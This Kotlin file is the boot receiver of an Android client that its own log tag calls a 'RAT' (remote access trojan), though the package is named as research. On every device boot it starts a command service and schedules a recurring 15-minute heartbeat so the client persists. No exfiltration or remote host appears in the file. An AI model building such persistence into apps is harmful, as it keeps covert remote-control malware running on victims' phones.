package com.security.AndroidResearchClient.client.receiver

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.util.Log
import com.security.AndroidResearchClient.client.service.CommandService
import androidx.work.*
import com.security.AndroidResearchClient.client.worker.HeartbeatWorker
import java.util.concurrent.TimeUnit

class BootReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED) {
            Log.d("RAT_BOOT", "Boot completed - starting service")

            val serviceIntent = Intent(context, CommandService::class.java)
            context.startForegroundService(serviceIntent)

            val periodicWork = PeriodicWorkRequestBuilder<HeartbeatWorker>(
                15, TimeUnit.MINUTES
            ).build()
            WorkManager.getInstance(context)
                .enqueueUniquePeriodicWork(
                    "heartbeat_backup",
                    ExistingPeriodicWorkPolicy.KEEP,
                    periodicWork
                )
        }
    }
}
